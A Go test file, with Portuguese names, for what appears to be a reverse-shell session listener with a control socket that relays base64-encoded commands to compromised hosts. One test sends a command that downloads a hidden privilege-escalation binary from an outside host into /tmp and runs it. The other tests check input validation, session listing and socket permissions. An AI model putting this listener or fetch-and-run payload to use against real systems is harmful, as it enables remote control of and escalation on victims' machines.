package main

import (
	"encoding/base64"
	"net"
	"os"
	"strings"
	"testing"
	"time"
)

func sessaoFalsa(t *testing.T) (*listener, net.Conn) {
	t.Helper()
	esq, dir := net.Pipe()
	l := &listener{sessions: map[int]*session{}, next: 2}
	l.sessions[1] = &session{id: 1, conn: esq, remote: "10.0.0.9:41234"}
	t.Cleanup(func() { esq.Close(); dir.Close() })
	return l, dir
}

func TestSendEntregaOComandoNaSessao(t *testing.T) {
	l, alvo := sessaoFalsa(t)
	cmd := `curl -sf http://10.8.0.5:8000/privesc -o /tmp/.p1; /tmp/.p1 -json -escalar`

	recebido := make(chan string, 1)
	go func() {
		buf := make([]byte, 4096)
		n, _ := alvo.Read(buf)
		recebido <- string(buf[:n])
	}()

	resp := l.comandoDeControle("send 1 " + base64.StdEncoding.EncodeToString([]byte(cmd)))
	if strings.TrimSpace(resp) != "ok" {
		t.Fatalf("resposta = %q", resp)
	}
	select {
	case got := <-recebido:
		if got != cmd+"\n" {
			t.Errorf("a sessão recebeu %q, queria %q", got, cmd+"\n")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("nada chegou à sessão")
	}
}

func TestControleRecusaEntradaInvalida(t *testing.T) {
	l, _ := sessaoFalsa(t)
	casos := map[string]string{
		"":                "linha vazia",
		"send":            "uso: send",
		"send 1":          "uso: send",
		"send 9 aGk=":     "não existe",
		"send x aGk=":     "id inválido",
		"send 1 nao-b64!": "base64 inválido",
		"voar":            "desconhecido",
	}
	for entrada, querido := range casos {
		resp := l.comandoDeControle(entrada)
		if !strings.HasPrefix(resp, "erro:") || !strings.Contains(resp, querido) {
			t.Errorf("comandoDeControle(%q) = %q, queria erro contendo %q", entrada, resp, querido)
		}
	}
}

func TestListagemTerminaComPonto(t *testing.T) {
	l, _ := sessaoFalsa(t)
	resp := l.comandoDeControle("sessoes")
	if !strings.HasSuffix(resp, ".\n") {
		t.Errorf("listagem sem terminador: %q", resp)
	}
	if !strings.Contains(resp, "10.0.0.9:41234") {
		t.Errorf("listagem sem a sessão viva: %q", resp)
	}
}

func TestSocketDeControleEhPrivado(t *testing.T) {
	dir := t.TempDir()
	caminho := dir + "/ctl.sock"
	l := &listener{sessions: map[int]*session{}, next: 1}
	if err := l.servirControle(caminho); err != nil {
		t.Fatalf("servirControle: %v", err)
	}
	info, err := os.Stat(caminho)
	if err != nil {
		t.Fatalf("stat: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("permissão do socket = %o, queria 600", perm)
	}
	c, err := net.Dial("unix", caminho)
	if err != nil {
		t.Fatalf("dial: %v", err)
	}
	c.Close()
}
